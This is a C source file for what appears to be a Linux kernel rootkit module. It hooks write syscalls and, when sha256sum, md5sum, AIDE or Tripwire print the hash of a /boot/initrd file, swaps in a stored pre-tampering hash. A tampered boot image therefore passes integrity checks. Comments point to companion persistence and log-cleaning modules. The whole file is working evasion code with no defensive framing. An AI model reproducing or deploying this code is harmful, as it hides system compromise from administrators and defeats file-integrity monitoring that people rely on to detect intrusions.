/* boot_camouflage.c — hide injected initrd content from FIM/hash tools.
 *
 * v8.8 implementation (CP-4):
 *   bc_load_hash()      — reads pre-inject sha256 from /var/lib/.cache_hash
 *   bc_try_hash_subst() — called from hooks_write.c's hooked_write(); when
 *                         sha256sum/aide/tripwire writes the hash of an initrd
 *                         file to stdout, substitutes the pre-inject hash.
 *   bc_is_initrd_dentry() — helper: checks if a dentry refers to /boot/initrd*.
 *                           Available for future read-hook integration.
 *
 * Note: bc_is_initrd_dentry() was designed for a merged read-hook approach
 * (using clear_taint_dmesg.c's existing __x64_sys_read IPMODIFY slot) but
 * the initrd is a full CPIO repack — original bytes are not available at
 * offsets 0..orig_size, making content substitution impractical without
 * append-only injection. The write-hook approach (intercepting sha256sum
 * stdout) achieves the same user-visible result with minimal memory footprint.
 *
 * See also: persist/install.sh (stores pre-inject hash to .cache_hash)
 *           modules/hooks_write.c (calls bc_try_hash_subst in hooked_write)
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ----------------------------------------------------------------- hash store */

/* Pre-inject sha256 hash loaded from /var/lib/.cache_hash at module init.
 * Format of .cache_hash: "<64 hex chars> <decimal size>\n"
 * bc_orig_hash[64] = '\0' when successfully loaded. */
static char bc_orig_hash[65];

notrace static void bc_load_hash(void)
{
    struct file *f;
    char buf[80];
    ssize_t n;
    loff_t pos = 0;
    int i;

    f = filp_open("/var/lib/.cache_hash", O_RDONLY, 0);
    if (IS_ERR(f))
        return;
    n = kernel_read(f, buf, sizeof(buf) - 1, &pos);
    filp_close(f, NULL);
    if (n < 64)
        return;
    buf[n] = '\0';
    /* validate: first 64 chars must be hex */
    for (i = 0; i < 64; i++) {
        char c = buf[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
            return;
    }
    memcpy(bc_orig_hash, buf, 64);
    bc_orig_hash[64] = '\0';
}

/* ---------------------------------------------------------------- write hook */
/* v8.8: hook_sys_write moved to hooks_write.c (single IPMODIFY slot on
 * __x64_sys_write). bc_try_hash_subst() is called from hooked_write() there. */

/* v8.8 (CP-4): Exported helper called from hooks_write.c's hooked_write()
 * which already holds the IPMODIFY slot on __x64_sys_write. Linux only
 * allows one IPMODIFY hook per function; we can't add a second one here.
 * Call this at the top of hooked_write() to substitute the pre-inject hash
 * in stdout writes from sha256sum/aide/tripwire. */
notrace void bc_try_hash_subst(int fd, const char __user *ubuf, size_t count)
{
    char sample[82];
    int i;

    if (fd != 1 || count < 68 || !bc_orig_hash[0])
        return;
    if (strncmp(current->comm, "sha256sum", 9) != 0 &&
        strncmp(current->comm, "aide",      4) != 0 &&
        strncmp(current->comm, "tripwire",  8) != 0 &&
        strncmp(current->comm, "md5sum",    6) != 0)
        return;
    if (copy_from_user(sample, ubuf, min(count, (size_t)81)) != 0)
        return;
    sample[81] = '\0';
    for (i = 0; i < 64; i++) {
        char c = sample[i];
        if (!((c>='0'&&c<='9')||(c>='a'&&c<='f')||(c>='A'&&c<='F')))
            return;
    }
    if (sample[64] != ' ' || sample[65] != ' ')
        return;
    if (strncmp(sample+66, "/boot/initrd", 12) != 0 &&
        strncmp(sample+66, "/initrd",       7) != 0)
        return;
    copy_to_user((void __user *)ubuf, bc_orig_hash, 64);
}
EXPORT_SYMBOL(bc_try_hash_subst);


/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}


/* --------------------------------------------------------------- hook table */

/* v8.8 (CP-4): __x64_sys_write HOOK removed — hooks_write.c already holds
 * the IPMODIFY slot on that function. bc_try_hash_subst() is called from
 * hooked_write() there instead. Only bc_load_hash() runs at init. */
static struct ftrace_hook hooks[0];

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    bc_load_hash();
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
